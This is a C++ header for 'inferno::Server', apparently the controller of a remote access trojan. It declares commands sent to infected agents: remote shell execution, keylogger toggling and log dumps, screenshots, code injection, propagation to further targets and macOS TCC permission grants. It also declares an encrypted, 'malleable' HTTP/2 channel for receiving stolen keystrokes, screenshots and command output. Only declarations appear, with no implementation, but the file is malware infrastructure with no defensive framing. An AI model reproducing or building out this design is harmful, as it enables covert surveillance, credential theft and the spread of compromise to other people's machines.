#pragma once

#include "../../common/include/Socket.hpp"
#include "../../common/include/Packet.hpp"
#include "Http2Server.hpp"
#include <QObject>
#include <QString>
#include <QVector>
#include <vector>
#include <list>
#include <deque>
#include <mutex>
#include <cstdint>
#include <ctime>

namespace inferno {

class Server : public QObject {
    Q_OBJECT
public:
    struct ClientContext {
        Socket socket;
        std::vector<uint8_t> buffer;
    };

    struct Http2ClientContext {
        int                  http2_id;
        uint8_t              session_key[Packet::SESSION_KEY_SIZE]{};
        uint64_t             send_counter = 0;
        uint64_t             recv_counter = 0;
        bool                 malleable = false;
        bool                 greeting_sent = false;
        std::vector<uint8_t> buffer;
        std::deque<std::pair<uint16_t, std::string>> pending_commands;
    };

    explicit Server(uint16_t port = 0, uint16_t http2_port = 0, QObject* parent = nullptr);
    ~Server() override;
    Server(const Server&)            = delete;
    Server& operator=(const Server&) = delete;

    bool start();
    void run();
    void stop();

    void sendShellCommand(const QString& ip, const QString& cmd);
    void requestProcessList(const QString& ip);
    void toggleKeylogger(const QString& ip, bool active);
    void requestKeylogDump(const QString& ip);
    void disconnectAgent(const QString& ip);
    void sendPropagationCommand(const QString& ip, uint8_t cmd, const QString& target);
    void sendInjectCommand(const QString& ip, const QString& targetPath);
    void sendScreenshotCommand(const QString& ip, uint8_t subtype = 1);
    void sendTccGrantCommand(const QString& ip, const QString& bundleId);

    [[nodiscard]] bool     isRunning() const;
    [[nodiscard]] uint16_t getPort()   const;

signals:
    void agentConnected(const QString& ip, const QString& info);
    void agentDisconnected(const QString& ip);
    void shellOutputReceived(const QString& ip, const QString& output);
    void processListReceived(const QString& ip, const QString& output);
    void keylogReceived(const QString& ip, const QString& data);
    void propagationResultReceived(const QString& ip, const QString& result);
    void scanResultReceived(const QString& ip, const QString& report);
    void injectResultReceived(const QString& ip, bool success, const QString& targetPath);
    void screenshotReceived(const QString& ip, const QByteArray& jpeg,
                            int width, int height, bool success);
    void tccGrantResultReceived(const QString& ip, const QString& bundleId,
                                bool success);
    void statusMessage(const QString& message);

private:
    void processPacketBuffer(ClientContext& client);
    void processHttp2Packet(Http2ClientContext& client);
    void onHttp2Data(int client_id, const uint8_t* data, size_t len);
    void H2ClientDisconnected(int client_id);
    int  sendToHttp2Client(int http2_id, uint16_t opcode, const std::string& payload);
    void enqueueH2Command(int http2_id, uint16_t opcode, const std::string& payload);
    void flushPendingH2Commands(int http2_id);
    Http2ClientContext* findHttp2Client(int http2_id);

private:
    Socket                     m_listen_socket;
    std::vector<ClientContext> m_clients;
    uint16_t                   m_port;
    bool                       m_running;
    time_t                     m_last_heartbeat;
    uint16_t                   m_http2_port;

#ifdef INFERNO_HAVE_NGHTTP2
    Http2Server                      m_http2;
    std::list<Http2ClientContext>    m_http2_clients;
    std::mutex                       m_h2_mutex;
#endif

    static std::string buildCmdExecPacket(const std::string& command);
    static std::string sanitizeOutput(const std::string& s, size_t offset, size_t len);
};

} // namespace inferno